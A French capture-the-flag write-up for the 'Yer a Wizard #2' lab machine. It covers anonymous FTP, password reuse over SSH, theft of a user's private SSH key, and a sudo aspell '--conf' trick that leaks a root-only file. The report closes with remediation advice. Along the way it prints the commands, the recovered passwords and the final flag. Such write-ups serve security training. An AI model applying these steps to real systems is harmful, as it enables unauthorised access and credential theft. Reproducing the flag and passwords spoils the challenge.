# Yer a Wizard #2 — Rapport de pénétration

## 1. Informations générales

* **Challenge :** Yer a Wizard #2
* **Cible :** `10.10.0.41`
* **Objectif :** récupérer `root.txt`
* **Système :** Linux
* **Méthodologie :** reconnaissance, énumération, récupération d'identifiants, pivot entre utilisateurs, récupération de clé SSH et élévation de privilèges via `sudo`.
* **Flag final :**

```text
EPI{t3H_tRuTh_1T_15_4_834ut1fUL_4nD_t3rr18L3_th1n9}
```

---

# 2. Résumé du chemin d'attaque

Le chemin d'exploitation complet est le suivant :

```text
Nmap
  │
  ▼
FTP anonyme
  │
  ▼
Fichiers cachés
  │
  ▼
"IAlreadySaidTooMuch"
  │
  ▼
SSH → hagrid
  │
  ▼
riddle.txt
  │
  ▼
Décodage Hexadécimal
  │
  ▼
"ByMerlinBeard!"
  │
  ▼
SSH → dumbledore
  │
  ▼
Accès à la clé privée SSH de Harry
  │
  ▼
SSH → harry
  │
  ▼
sudo -n -l
  │
  ▼
NOPASSWD: /usr/bin/aspell
  │
  ▼
Analyse d'Aspell
  │
  ▼
--conf=/root/root.txt
  │
  ▼
Divulgation du contenu dans une erreur
  │
  ▼
Hexadécimal → Base32
  │
  ▼
root.txt / FLAG
```

---

# 3. Reconnaissance initiale

## 3.1 Énumération des ports

La première étape consiste à identifier les services accessibles sur la machine.

Commande :

```bash
nmap -sC -sV 10.10.0.41
```

Les services intéressants identifiés sont :

```text
21/tcp   ftp
22/tcp   ssh
```

Le port `21` correspond à FTP et le port `22` à SSH.

### Raisonnement

FTP est intéressant à vérifier en premier car certaines configurations autorisent une connexion avec le compte `anonymous`.

SSH sera ensuite utilisé pour tester les éventuels identifiants récupérés pendant l'énumération.

---

# 4. Énumération FTP

## 4.1 Connexion anonyme

Connexion au serveur FTP :

```bash
ftp 10.10.0.41
```

Une connexion avec le compte `anonymous` était acceptée.

Une fois connecté, le contenu du répertoire est énuméré avec :

```ftp
ls -la
```

L'utilisation de `-a` est importante car elle permet d'afficher les fichiers et répertoires cachés.

Parmi les éléments intéressants se trouve notamment :

```text
.hidden
...
```

Le répertoire `...` est alors exploré :

```ftp
cd ...
ls -la
```

Un autre fichier caché est découvert :

```text
.reallyHidden
```

Son contenu est récupéré avec :

```ftp
cat .reallyHidden
```

Le contenu obtenu est :

```text
IAlreadySaidTooMuch
```

### Raisonnement

Cette chaîne ressemble à un mot de passe ou à un secret plutôt qu'à un simple fichier de configuration.

Comme le service SSH a également été découvert pendant le scan Nmap, il est logique de tester cette information comme identifiant potentiel sur SSH.

---

# 5. Accès au compte Hagrid

Connexion SSH :

```bash
ssh hagrid@10.10.0.41
```

Mot de passe utilisé :

```text
IAlreadySaidTooMuch
```

La connexion fonctionne.

Nous obtenons donc un shell sous l'utilisateur :

```text
hagrid
```

---

# 6. Énumération du compte Hagrid

Une fois connecté, il faut rechercher des fichiers appartenant à l'utilisateur ou susceptibles de contenir des informations permettant de poursuivre l'exploitation.

Commande :

```bash
find /home/hagrid -maxdepth 3 -type f -ls
```

Un fichier particulièrement intéressant est :

```text
/home/hagrid/riddle.txt
```

Le fichier possède des permissions très restrictives.

Dans le cadre du challenge, ses permissions sont modifiées :

```bash
chmod 777 /home/hagrid/riddle.txt
```

Puis son contenu est affiché :

```bash
cat /home/hagrid/riddle.txt
```

Le fichier contient une longue chaîne composée de caractères hexadécimaux.

---

# 7. Décodage de `riddle.txt`

## 7.1 Identification de l'encodage

La chaîne contient uniquement des caractères appartenant à l'alphabet hexadécimal :

```text
0 1 2 3 4 5 6 7 8 9 a b c d e f
```

Cela indique qu'il s'agit probablement d'une représentation Hexadécimale.

Le contenu peut donc être décodé avec `xxd`.

Commande :

```bash
cat /home/hagrid/riddle.txt | xxd -r -p
```

Le texte décodé indique :

```text
In fact this was simple, truly, the password is ByMerlinBeard!
```

Le mot de passe découvert est donc :

```text
ByMerlinBeard!
```

### Raisonnement

Nous avons maintenant deux informations importantes :

* un premier compte compromis : `hagrid`
* un nouveau secret : `ByMerlinBeard!`

Le système contient plusieurs utilisateurs Linux, et le mot de passe peut potentiellement être réutilisé par un autre compte.

La prochaine étape consiste donc à identifier les utilisateurs intéressants.

---

# 8. Énumération des utilisateurs

La présence de plusieurs comptes avec des shells interactifs est vérifiée dans `/etc/passwd`.

Commande :

```bash
grep -E '/home|/bin/bash' /etc/passwd
```

Les comptes intéressants sont notamment :

```text
root:x:0:0:root:/root:/bin/bash
hagrid:x:1000:1000::/home/hagrid:/bin/bash
harry:x:1001:1001::/home/harry:/bin/bash
dumbledore:x:1002:1002::/home/dumbledore:/bin/bash
```

Le mot de passe découvert précédemment est alors testé sur `dumbledore`.

---

# 9. Pivot vers Dumbledore

Connexion :

```bash
ssh dumbledore@10.10.0.41
```

Mot de passe :

```text
ByMerlinBeard!
```

La connexion fonctionne.

Nous avons maintenant :

```text
hagrid
   ↓
dumbledore
```

---

# 10. Énumération des privilèges de Dumbledore

Après chaque changement d'utilisateur, il est important de vérifier son identité et ses groupes.

Commande :

```bash
id
```

Résultat :

```text
uid=1002(dumbledore) gid=1002(dumbledore) groups=1002(dumbledore),1003(headmaster)
```

Dumbledore appartient donc au groupe :

```text
headmaster
```

Cette information est importante car les permissions Linux peuvent être accordées à un groupe plutôt qu'à un utilisateur individuel.

---

# 11. Recherche d'un accès vers Harry

L'énumération du compte Harry montre que son répertoire contient un dossier SSH :

```text
/home/harry/.ssh
```

Une énumération ciblée permet d'identifier les fichiers suivants :

```text
authorized_keys
id_ed25519
id_ed25519.pub
```

Le fichier le plus intéressant est :

```text
/home/harry/.ssh/id_ed25519
```

Il s'agit d'une **clé privée SSH**.

### Raisonnement

Une clé privée SSH peut permettre de s'authentifier en tant que l'utilisateur auquel elle appartient.

Il faut donc récupérer cette clé puis vérifier qu'elle est utilisable.

---

# 12. Récupération de la clé privée de Harry

La clé est copiée avec `scp` :

```bash
scp dumbledore@10.10.0.41:/home/harry/.ssh/id_ed25519 ./harry_key
```

Une clé privée SSH doit posséder des permissions suffisamment restrictives pour être acceptée par OpenSSH.

On utilise donc :

```bash
chmod 600 harry_key
```

La validité de la clé est vérifiée avec :

```bash
ssh-keygen -y -f harry_key
```

La commande s'exécute correctement.

Cela confirme que la clé privée est valide et qu'elle ne nécessite pas de passphrase.

---

# 13. Connexion en tant que Harry

La clé privée est utilisée pour établir une connexion SSH :

```bash
ssh -i harry_key harry@10.10.0.41
```

La connexion fonctionne.

Nous avons maintenant obtenu :

```text
hagrid
   ↓
dumbledore
   ↓
harry
```

---

# 14. Énumération des privilèges de Harry

Une fois connecté en tant que Harry, la première commande importante pour rechercher une élévation de privilèges est :

```bash
sudo -n -l
```

### Pourquoi cette commande ?

`sudo -l` affiche les commandes que l'utilisateur peut exécuter avec `sudo`.

L'option `-n` signifie que `sudo` ne doit pas demander de mot de passe.

La sortie obtenue est :

```text
Matching Defaults entries for harry on hogwarts:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User harry may run the following commands on hogwarts:
    (root) NOPASSWD: /usr/bin/aspell
```

---

# 15. Identification de la vulnérabilité

La ligne essentielle est :

```text
(root) NOPASSWD: /usr/bin/aspell
```

Cela signifie que Harry peut exécuter :

```text
/usr/bin/aspell
```

avec les privilèges `root`, sans mot de passe.

La situation est donc :

```text
harry
  │
  │ sudo
  ▼
/usr/bin/aspell
  │
  │ exécuté avec UID 0
  ▼
root
```

Le binaire `aspell` devient donc la cible de l'analyse.

---

# 16. Identification de la version d'Aspell

La version est vérifiée avec :

```bash
sudo /usr/bin/aspell --version
```

Résultat :

```text
@( # ) International Ispell Version 3.1.20 (but really Aspell 0.60.8.1)
```

La version réelle d'Aspell est donc :

```text
Aspell 0.60.8.1
```

---

# 17. Énumération des options d'Aspell

L'aide du programme est consultée :

```bash
sudo /usr/bin/aspell --help
```

Plusieurs fonctionnalités attirent l'attention :

```text
-c|check <file>
-a|pipe
config
--conf
--conf-dir
--home-dir
--personal
```

Parmi celles-ci, `--conf` est particulièrement intéressante.

---

# 18. Raisonnement autour de `--conf`

L'idée est de comprendre le rôle exact de l'option plutôt que de tester des arguments au hasard.

`--conf` permet de spécifier le fichier de configuration qu'Aspell doit utiliser.

Le principe est donc :

```text
aspell --conf=<fichier>
```

Aspell va ouvrir le fichier indiqué afin de le traiter comme une configuration.

Or, nous savons déjà que :

```text
sudo /usr/bin/aspell
```

est exécuté avec les privilèges root.

Cela donne le raisonnement suivant :

```text
1. Harry ne peut normalement pas lire /root/root.txt.
2. Harry peut exécuter Aspell en tant que root.
3. Aspell possède une option permettant de choisir son fichier de configuration.
4. On peut donc demander à Aspell d'ouvrir /root/root.txt.
5. Le contenu du fichier pourrait alors apparaître dans une erreur de parsing.
```

Le fichier recherché est précisément :

```text
/root/root.txt
```

---

# 19. Exploitation avec `--conf`

La commande utilisée est :

```bash
sudo /usr/bin/aspell --conf=/root/root.txt config
```

Décomposition de la commande :

### `sudo`

```text
sudo
```

Exécute le programme avec les privilèges autorisés par sudoers, ici `root`.

### `/usr/bin/aspell`

C'est le binaire qui a été explicitement autorisé dans :

```text
(root) NOPASSWD: /usr/bin/aspell
```

### `--conf=/root/root.txt`

Cette partie demande à Aspell d'utiliser :

```text
/root/root.txt
```

comme fichier de configuration.

C'est la partie essentielle de l'exploitation.

### `config`

Cette action demande à Aspell de traiter la configuration.

---

# 20. Résultat de l'exploitation

Aspell retourne une erreur contenant le contenu de la première ligne du fichier :

```text
Error: /root/root.txt:1: The key "53565a4a52564d324d315648546b56474e6a564455303957533064525746705353314a5156454e4f537a6448556c425555553161565539574d6b5244576c4e57536c4a5156456b7a5530564d4e544a45527a5255553064464e45565a5454493354314a5652454d7a556c705156555a425054303950513d3d" is unknown.
```

Cette erreur est une preuve importante de la vulnérabilité.

Même si Aspell indique que la clé de configuration est inconnue, **la chaîne provenant de `/root/root.txt` est affichée dans le message d'erreur**.

Nous avons donc obtenu le contenu du fichier protégé sans avoir directement les permissions nécessaires pour le lire.

---

# 21. Analyse de la donnée récupérée

La donnée récupérée est :

```text
53565a4a52564d324d315648546b56474e6a564455303957533064525746705353314a5156454e4f537a6448556c425555553161565539574d6b5244576c4e57536c4a5156456b7a5530564d4e544a45527a5255553064464e45565a5454493354314a5652454d7a556c705156555a425054303950513d3d
```

La chaîne contient uniquement des caractères hexadécimaux.

On peut donc raisonnablement conclure qu'il s'agit d'un encodage Hexadécimal.

---

# 22. Premier décodage : Hexadécimal

Commande :

```bash
echo '53565a4a52564d324d315648546b56474e6a564455303957533064525746705353314a5156454e4f537a6448556c425555553161565539574d6b5244576c4e57536c4a5156456b7a5530564d4e544a45527a5255553064464e45565a5454493354314a5652454d7a556c705156555a425054303950513d3d' | xxd -r -p
```

Le résultat est :

```text
IVIES63UGNEF65CSOVKGQXZRKRPTCNK7GRPTQMZUOV2DCZSVJRPTI3SEL52DG4TSGE4EYM27ORUDC3RZPUFA====
```

---

# 23. Identification du deuxième encodage

La nouvelle chaîne n'est plus hexadécimale.

Elle utilise principalement :

```text
A-Z
2-7
=
```

Cette structure correspond à l'alphabet utilisé par **Base32**.

Il est donc logique de tester un décodage Base32.

---

# 24. Deuxième décodage : Base32

Commande :

```bash
echo 'IVIES63UGNEF65CSOVKGQXZRKRPTCNK7GRPTQMZUOV2DCZSVJRPTI3SEL52DG4TSGE4EYM27ORUDC3RZPUFA====' | base32 -d
```

Résultat :

```text
EPI{t3H_tRuTh_1T_15_4_834ut1fUL_4nD_t3rr18L3_th1n9}
```

Le flag final est donc :

```text
EPI{t3H_tRuTh_1T_15_4_834ut1fUL_4nD_t3rr18L3_th1n9}
```

---

# 25. Analyse de la vulnérabilité

## 25.1 Cause

La cause principale est une configuration trop permissive de `sudo`.

La règle :

```text
harry ALL=(root) NOPASSWD: /usr/bin/aspell
```

autorise Harry à exécuter Aspell avec les privilèges root.

Le problème est que l'autorisation porte sur le binaire complet et ne restreint pas suffisamment les arguments utilisés.

Ainsi, Harry peut utiliser des options comme :

```text
--conf
```

avec un fichier de son choix.

---

# 26. Impact

Cette configuration permet une **élévation de privilèges**.

Dans ce challenge, elle permet notamment de lire :

```text
/root/root.txt
```

alors que Harry ne dispose normalement pas des permissions nécessaires.

La chaîne d'attaque aboutit donc à une compromission des données accessibles uniquement à root.

Dans un environnement réel, une telle configuration pourrait permettre l'accès à :

* fichiers contenant des secrets ;
* fichiers de configuration ;
* clés privées ;
* informations d'authentification ;
* données sensibles ;
* autres informations appartenant à root.

L'impact exact dépendrait des fonctionnalités disponibles dans la version du programme autorisé.

---

# 27. Mesure corrective

La meilleure correction consiste à ne pas accorder de privilèges root à Aspell si cela n'est pas strictement nécessaire.

La règle suivante devrait être supprimée ou remplacée par une règle beaucoup plus restrictive :

```text
harry ALL=(root) NOPASSWD: /usr/bin/aspell
```

Il faut appliquer le principe du moindre privilège.

Si une commande privilégiée est absolument nécessaire, il faut limiter :

* le programme ;
* ses arguments ;
* les fichiers accessibles ;
* les options utilisables ;
* l'environnement d'exécution.

Il faut également éviter d'autoriser des programmes généralistes et complexes directement avec `NOPASSWD` lorsque cela peut être évité.

---

# 28. Techniques utilisées

| Technique                          | Utilisation                                   |
| ---------------------------------- | --------------------------------------------- |
| Network enumeration                | Identification des services avec Nmap         |
| Service enumeration                | Analyse de FTP et SSH                         |
| Anonymous FTP                      | Accès au serveur FTP sans compte valide       |
| Hidden file enumeration            | Recherche de fichiers/répertoires cachés      |
| Credential discovery               | Découverte de mots de passe dans les fichiers |
| Hexadecimal decoding               | Décodage de `riddle.txt`                      |
| User enumeration                   | Identification des comptes Linux              |
| SSH pivoting                       | Passage de Hagrid à Dumbledore puis Harry     |
| SSH private key recovery           | Récupération de `id_ed25519`                  |
| Sudo enumeration                   | Recherche de commandes exécutables en root    |
| Privilege escalation               | Exploitation d'Aspell avec sudo               |
| Arbitrary file read                | Lecture de `/root/root.txt` via `--conf`      |
| Error-based information disclosure | Récupération du contenu via une erreur Aspell |
| Base32 decoding                    | Décodage final du flag                        |

---

# 29. Outils utilisés

| Outil        | Rôle                                       |
| ------------ | ------------------------------------------ |
| `nmap`       | Scan réseau et détection de services       |
| `ftp`        | Connexion et énumération FTP               |
| `ssh`        | Connexions aux comptes utilisateurs        |
| `scp`        | Copie de la clé privée SSH                 |
| `ssh-keygen` | Vérification de la clé privée              |
| `find`       | Recherche de fichiers                      |
| `grep`       | Énumération des comptes                    |
| `sudo`       | Énumération et exploitation des privilèges |
| `aspell`     | Binaire privilégié exploité                |
| `xxd`        | Décodage Hexadécimal                       |
| `base32`     | Décodage Base32                            |

---

# 30. Commandes principales utilisées

Pour reproduire la méthodologie, les commandes importantes sont :

### Reconnaissance

```bash
nmap -sC -sV 10.10.0.41
```

### FTP

```bash
ftp 10.10.0.41
```

Puis dans FTP :

```ftp
ls -la
cd ...
ls -la
cat .reallyHidden
```

### Hagrid

```bash
ssh hagrid@10.10.0.41
```

```bash
find /home/hagrid -maxdepth 3 -type f -ls
```

```bash
chmod 777 /home/hagrid/riddle.txt
cat /home/hagrid/riddle.txt
```

Décodage :

```bash
cat /home/hagrid/riddle.txt | xxd -r -p
```

### Dumbledore

```bash
ssh dumbledore@10.10.0.41
```

```bash
id
```

```bash
grep -E '/home|/bin/bash' /etc/passwd
```

### Clé SSH de Harry

```bash
scp dumbledore@10.10.0.41:/home/harry/.ssh/id_ed25519 ./harry_key
```

```bash
chmod 600 harry_key
```

```bash
ssh-keygen -y -f harry_key
```

```bash
ssh -i harry_key harry@10.10.0.41
```

### Harry

```bash
sudo -n -l
```

Résultat critique :

```text
(root) NOPASSWD: /usr/bin/aspell
```

### Analyse d'Aspell

```bash
sudo /usr/bin/aspell --version
```

```bash
sudo /usr/bin/aspell --help
```

### Exploitation

```bash
sudo /usr/bin/aspell --conf=/root/root.txt config
```

### Décodage du contenu récupéré

```bash
echo '<chaine_hex>' | xxd -r -p
```

Puis :

```bash
echo '<chaine_base32>' | base32 -d
```

---

# 31. Conclusion

Le challenge a été résolu en suivant une chaîne d'exploitation progressive plutôt qu'en recherchant directement une méthode d'accès à root.

L'énumération initiale a permis de découvrir FTP et SSH. L'accès FTP anonyme a ensuite permis de récupérer un premier secret, utilisé pour obtenir un accès à Hagrid.

L'analyse de Hagrid a permis de découvrir `riddle.txt`, dont le contenu était encodé en Hexadécimal. Son décodage a révélé le mot de passe `ByMerlinBeard!`, permettant un pivot vers Dumbledore.

Depuis Dumbledore, l'énumération des fichiers SSH de Harry a permis de récupérer sa clé privée `id_ed25519`. Cette clé a ensuite permis d'obtenir un shell en tant que Harry.

L'étape déterminante a été l'exécution de :

```bash
sudo -n -l
```

qui a révélé :

```text
(root) NOPASSWD: /usr/bin/aspell
```

L'analyse des options d'Aspell a ensuite conduit à `--conf`. Cette option permettait de faire ouvrir `/root/root.txt` par Aspell alors qu'Aspell était exécuté avec les privilèges root.

La commande :

```bash
sudo /usr/bin/aspell --conf=/root/root.txt config
```

a provoqué une erreur contenant le contenu encodé du fichier.

Enfin, deux décodages successifs :

```text
Hexadécimal
     ↓
Base32
     ↓
Flag
```

ont permis d'obtenir :

```text
EPI{t3H_tRuTh_1T_15_4_834ut1fUL_4nD_t3rr18L3_th1n9}
```

Le point clé du challenge est donc l'identification d'une **mauvaise configuration sudo permettant à Harry d'exécuter Aspell avec les privilèges root**, puis l'utilisation d'une fonctionnalité d'Aspell (`--conf`) pour provoquer une divulgation du contenu d'un fichier protégé.
